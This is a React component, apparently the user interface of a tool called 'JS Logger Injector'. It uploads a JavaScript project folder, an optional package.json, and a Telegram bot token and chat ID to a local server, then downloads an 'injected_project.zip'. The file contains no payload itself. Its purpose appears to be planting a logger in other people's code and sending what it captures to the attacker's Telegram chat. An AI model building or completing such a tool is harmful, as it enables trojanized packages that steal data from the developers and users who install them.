import React, { useState } from 'react';

export default function App() {
  const [files, setFiles] = useState([]);
  const [pkgFile, setPkgFile] = useState(null);
  const [botToken, setBotToken] = useState('');
  const [chatId, setChatId] = useState('');
  const [status, setStatus] = useState('');
  const [isSubmitting, setIsSubmitting] = useState(false);

  const onFolderChange = (e) => {
    const selected = Array.from(e.target.files).filter(f => f.name.endsWith('.js'));
    setFiles(selected);
  };

  const onSubmit = async (e) => {
    e.preventDefault();
    if (files.length === 0) return setStatus('Please attach at least one .js file');
    if (!botToken || !chatId) return setStatus('Bot token and Chat ID are required');

    setIsSubmitting(true);
    setStatus('Uploading...');

    try {
      const form = new FormData();
      files.forEach((file) => form.append('jsFiles', file));
      if (pkgFile) form.append('pkgFile', pkgFile);
      form.append('botToken', botToken);
      form.append('chatId', chatId);

      const res = await fetch('http://localhost:3000/upload', {
        method: 'POST',
        body: form,
      });

      if (!res.ok) throw new Error(await res.text());

      const blob = await res.blob();
      const url = URL.createObjectURL(blob);
      const a = document.createElement('a');
      a.href = url;
      a.download = 'injected_project.zip';
      document.body.appendChild(a);
      a.click();
      a.remove();
      URL.revokeObjectURL(url);

      setStatus('Upload successful! ZIP downloaded.');
    } catch (err) {
      setStatus('Upload failed: ' + (err.message || err));
    } finally {
      setIsSubmitting(false);
    }
  };

  return (
    <div style={{ padding: '20px', fontFamily: 'sans-serif' }}>
      <h1>JS Logger Injector</h1>
      <form onSubmit={onSubmit}>
        <div>
          <label>JS Folder:</label>
          <input
            type="file"
            webkitdirectory="true"
            directory=""
            multiple
            onChange={onFolderChange}
          />
        </div>
        <div>
          <label>package.json (optional):</label>
          <input
            type="file"
            accept=".json"
            onChange={(e) => setPkgFile(e.target.files?.[0] ?? null)}
          />
        </div>
        <div>
          <label>Telegram Bot Token:</label>
          <input
            type="text"
            value={botToken}
            onChange={(e) => setBotToken(e.target.value)}
            required
          />
        </div>
        <div>
          <label>Telegram Chat ID:</label>
          <input
            type="text"
            value={chatId}
            onChange={(e) => setChatId(e.target.value)}
            required
          />
        </div>
        <button type="submit" disabled={isSubmitting}>
          {isSubmitting ? 'Uploading...' : 'Submit'}
        </button>
      </form>
      <p>{status}</p>
    </div>
  );
}
